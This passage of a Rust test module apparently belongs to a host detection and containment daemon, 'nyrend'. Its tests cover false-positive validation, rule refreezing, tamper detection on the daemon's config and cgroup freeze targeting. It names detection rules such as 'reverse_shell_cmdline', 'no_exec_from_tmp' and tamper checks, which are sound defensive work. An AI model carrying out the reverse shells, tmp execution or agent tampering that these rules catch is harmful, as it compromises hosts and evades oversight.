        fpcheck::start(
            &out,
            &tokio::runtime::Handle::current(),
            frozen("model", c, None),
        );
        assert_eq!(
            fp_reports(&out),
            vec![(
                Some("human_only:reverse_shell_cmdline".into()),
                Some(0),
                None
            )]
        );
        let out = fp_out();
        let mut c = model_candidate(4245);
        c.rule = "tamper".into();
        let mut f = frozen("model", c, None);
        f.thawable = Some(false);
        fpcheck::start(&out, &tokio::runtime::Handle::current(), f);
        assert_eq!(
            fp_reports(&out),
            vec![(Some("thawable_false".into()), Some(0), None)]
        );
    }

    /// A rule that froze the same target too often reports `rule_refrozen`, and `validated`
    /// stays absent: no check ran.
    #[tokio::test]
    async fn rule_refrozen_and_unknown_report_why() {
        let out = fp_out();
        let c = candidate(4246);
        let key = nyren_detect::fpcheck::Rearm::rule_key("no_exec_from_tmp", &c);
        let cfg = out.fp.as_ref().unwrap();
        for _ in 0..cfg.settings.rule_max_freezes {
            cfg.rearm
                .lock()
                .unwrap()
                .froze(&key, std::time::Instant::now());
        }
        fpcheck::start(
            &out,
            &tokio::runtime::Handle::current(),
            frozen("rule", c.clone(), Some(fp_rule(true))),
        );
        assert_eq!(
            fp_reports(&out),
            vec![(Some("rule_refrozen".into()), Some(0), None)]
        );
        let out = fp_out();
        fpcheck::start(
            &out,
            &tokio::runtime::Handle::current(),
            frozen("rule", c, None),
        );
        assert_eq!(
            fp_reports(&out),
            vec![(Some("rule_unknown".into()), Some(0), None)]
        );
    }

    /// Validation off for a rule: exactly as without the check, nothing reported.
    #[tokio::test]
    async fn rule_exempt_from_validation_reports_nothing() {
        let out = fp_out();
        fpcheck::start(
            &out,
            &tokio::runtime::Handle::current(),
            frozen("rule", candidate(4247), Some(fp_rule(false))),
        );
        assert!(fp_reports(&out).is_empty());
    }

    /// `cargo test --release -p nyrend push_cost -- --ignored --nocapture`: the pipeline's cost
    /// per event over the benign fixtures, dry-run, no uplink.
    #[tokio::test]
    #[ignore]
    async fn push_cost() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../nyren-detect/fixtures/benign");
        let mut events = Vec::new();
        for f in fs::read_dir(dir).unwrap() {
            let path = f.unwrap().path();
            if path.extension().is_none_or(|e| e != "jsonl") {
                continue;
            }
            let f = std::fs::File::open(path).unwrap();
            events.extend(nyren_detect::event::read_jsonl(std::io::BufReader::new(f)).unwrap());
        }
        let mut per = Vec::new();
        for _ in 0..30 {
            let mut profile = Profile::strict();
            profile.evidence.access = nyren_detect::profile::EvidenceAccess::Off;
            let mut p = Pipeline::new(Options {
                control_plane: None,
                print: false,
                dry_run: true,
                threshold: None,
                model: None,
                profile,
                hold: None,
                licence_key: None,
                licence_gate: false,
                decision_mode: None,
            });
            let evs: Vec<Event> = (0..200).flat_map(|_| events.clone()).collect();
            let n = evs.len();
            let t = std::time::Instant::now();
            for ev in evs {
                p.push(ev);
            }
            per.push(t.elapsed().as_nanos() as f64 / n as f64);
        }
        per.sort_by(f64::total_cmp);
        println!(
            "push_cost: {} events x 200, 30 reps: median {:.0} ns/event, min {:.0}, max {:.0}",
            events.len(),
            per[15],
            per[0],
            per[29]
        );
    }

    /// What nyrend itself spawned (its own `systemctl stop` for stop_unit) is never a candidate;
    /// a foreign process in nyrend's unit doing the same still hits the tamper rule.
    #[tokio::test]
    async fn own_children_are_not_candidates_foreign_ones_are() {
        let mut profile = Profile::strict();
        profile.evidence.access = nyren_detect::profile::EvidenceAccess::Off;
        let mut p = Pipeline::new(Options {
            control_plane: None,
            print: false,
            dry_run: true,
            threshold: None,
            model: None,
            profile,
            hold: None,
            licence_key: None,
            licence_gate: false,
            decision_mode: None,
        });
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let tamper_by = |ppid: u32| {
            let mut ev = event(
                "nyrend.service",
                &["nyrend"],
                "cp",
                EventKind::Open {
                    path: "/etc/nyren/profile.toml".into(),
                    write: true,
                },
            );
            ev.proc.pid = child.id();
            ev.proc.ppid = ppid;
            ev
        };
        let claimed = |p: &Pipeline| p.shared.frozen.lock().unwrap().contains(&child.id());
        p.push(tamper_by(std::process::id()));
        assert!(!claimed(&p), "nyrend's own child became a candidate");
        p.push(tamper_by(600));
        assert!(
            claimed(&p),
            "a foreign process in nyrend.service was not flagged"
        );
        let _ = child.kill();
        let _ = child.wait();
    }

    /// A second hit while a guard is still freezing the unit waits for that incident and
    /// attaches to it, instead of a second freeze ("already frozen under ...").
    #[test]
    fn hit_during_a_guard_freeze_attaches() {
        let out = out();
        let tree = "unit:harness-svc.service";
        out.freezing(tree);
        assert!(out.attach(&candidate(5001)));
        assert!(out.enter(candidate(5002)).is_none());
        assert_eq!(related(&out), 0);
        out.open(tree, "inc-1", &unit_target(), true);
        assert_eq!(related(&out), 2);
    }

    /// After stop_unit or kill the unit's cgroup is gone: late hits from it attach to the
    /// incident that froze it; a hit for a gone unit with no incident is dropped.
    #[test]
    fn stopped_unit_keeps_its_incident() {
        let root = std::env::temp_dir().join(format!("nyrend-stopped-{}", std::process::id()));
        let dir = root.join("system.slice/harness-svc.service");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("cgroup.freeze"), "1").unwrap();
        let out = out_at(&root);
        let tree = "unit:harness-svc.service";
        out.open(tree, "inc-1", &unit_target(), true);
        fs::remove_dir_all(&dir).unwrap();
        let exited = u32::MAX / 2;
        let mut c = candidate(exited);
        c.target.system_unit = Some("system.slice/harness-svc.service".into());
        assert!(out.attach(&c));
        assert!(out.enter(c.clone()).is_none());
        assert_eq!(related(&out), 2);

        out.trees.lock().unwrap().clear();
        assert!(!out.attach(&c));
        assert!(out.gone(&c));
        fs::create_dir_all(&dir).unwrap();
        assert!(!out.gone(&c));
        let (target, _) = rest_of_tree(&root, &c);
        assert_eq!(target.pid, None);
        assert_eq!(target.unit.as_deref(), Some("harness-svc.service"));
        fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn user_unit_labels_do_not_target_same_named_host_units() {
        let root = std::env::temp_dir().join(format!("nyrend-user-unit-{}", std::process::id()));
        for unit in ["sshd.service", "nginx.service"] {
            fs::create_dir_all(root.join("system.slice").join(unit)).unwrap();
        }
        let set_user_unit = |c: &mut Candidate, unit: &str| {
            let path = format!("/user.slice/user-1000.slice/user@1000.service/app.slice/{unit}");
            c.target.unit = nyren_common::label_unit(&path).map(str::to_owned);
            c.target.system_unit = crate::enrich::host_unit_of(&path);
            assert_eq!(c.target.unit.as_deref(), Some(unit));
            // Under user.slice the recorded host unit is None (the user controls that subtree),
            // so no same-named host unit can be targeted.
            assert_eq!(c.target.system_unit, None);
        };

        let pid = std::process::id();
        let mut c = candidate(pid);
        set_user_unit(&mut c, "sshd.service");
        let target = target_of(&root, &c);
        assert_eq!(target.pid, Some(pid as i32));
        assert_eq!(target.unit, None);

        let mut exited = candidate(u32::MAX / 2);
        set_user_unit(&mut exited, "nginx.service");
        assert_eq!(rest_of_tree(&root, &exited).0, Target::default());
        assert!(out_at(&root).gone(&exited));
        fs::remove_dir_all(&root).unwrap();
    }

    /// A recorded unit outside /system.slice/ (nyren.slice/nyrend.service, init.scope, a container
    /// scope) never yields a unit freeze target: `unit_mode` keeps only a genuine system.slice
    /// cgroup, so the bare name from the qualified value falls through to a pid-only hold. This is
    /// what lets nyren.slice/nyrend.service group and scope distinctly without becoming a freeze
    /// target of a same-named user unit (which records None and so is pid-only too).
    #[test]
    fn non_system_slice_recorded_unit_is_pid_only() {
        let root = std::env::temp_dir().join(format!("nyrend-nonsys-{}", std::process::id()));
        fs::create_dir_all(root.join("system.slice/sshd.service")).unwrap();
        // A same-named system.slice cgroup exists: a non-system.slice recorded unit must NOT be
        // able to freeze it by its bare name (the pid-less exited path has no live cross-check).
        fs::create_dir_all(root.join("system.slice/worker.service")).unwrap();
        let pid = std::process::id();
        let mut c = candidate(pid);
        // nyren.slice host unit: qualified value, no system.slice cgroup of its own → pid-only.
        c.target.system_unit = Some("nyren.slice/nyrend.service".into());
        assert_eq!(target_of(&root, &c).unit, None);
        c.target.system_unit = Some("init.scope".into());
        assert_eq!(target_of(&root, &c).unit, None);
        // custom.slice/worker.service whose bare name collides with system.slice/worker.service:
        // neither the live (target_of) nor the exited (rest_of_tree) path may target that unit.
        c.target.system_unit = Some("custom.slice/worker.service".into());
        assert_eq!(target_of(&root, &c).unit, None);
        assert_eq!(rest_of_tree(&root, &c).0.unit, None);
        // A genuine system.slice unit still targets its unit by the bare name.
        c.target.system_unit = Some("system.slice/sshd.service".into());
        assert_eq!(target_of(&root, &c).unit.as_deref(), Some("sshd.service"));
        fs::remove_dir_all(&root).unwrap();
    }

    /// A unit-less candidate that exited: its live parent is frozen by pid with the comm and
    /// start time read now (the comm seen when flagged may be empty); a gone parent is dropped.
    #[test]
    fn exited_pid_only_candidate_targets_its_live_parent() {
        let out = out();
        let exited = u32::MAX / 2;
        let with_parent = |parent: u32| {
            let mut c = candidate(exited);
            c.target.unit = None;
            let mut ev = event("session-1.scope", &[""], "curl", sh(&["curl"]));
            ev.proc.pid = exited;
            ev.proc.ancestry = vec![(parent, String::new())];
            c.window.events.push(ev);
            c
        };
        let mut parent = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let c = with_parent(parent.id());
        let (t, _) = rest_of_tree(Path::new("/sys/fs/cgroup"), &c);
        assert_eq!(t.pid, Some(parent.id() as i32));
        assert_eq!(t.comm.as_deref(), Some("sleep"));
        assert_eq!(t.start, crate::enrich::proc_start(parent.id()));
        assert!(t.start.is_some());
        assert!(!out.gone(&c));
        let _ = parent.kill();
        let _ = parent.wait();
        let (t, what) = rest_of_tree(Path::new("/sys/fs/cgroup"), &c);
        assert_eq!(t, Target::default(), "{what}");
        assert!(out.gone(&c));
    }

    /// An exited candidate whose nearest live ancestor is PID 1 (systemd) is dropped: containment
    /// never aims at PID 1 (contain refuses it, opening a spurious incident).
    #[test]
    fn exited_candidate_under_pid1_is_dropped() {
        let out = out();
        let exited = u32::MAX / 2;
        let mut c = candidate(exited);
        c.target.unit = None;
        c.target.system_unit = None;
        let mut ev = event("session-1.scope", &[""], "sh", sh(&["sh"]));
        ev.proc.pid = exited;
        ev.proc.ancestry = vec![(1, "systemd".into())];
        c.window.events.push(ev);
        let (t, _) = rest_of_tree(Path::new("/sys/fs/cgroup"), &c);
        assert_eq!(t, Target::default());
        assert!(out.gone(&c));
    }
}
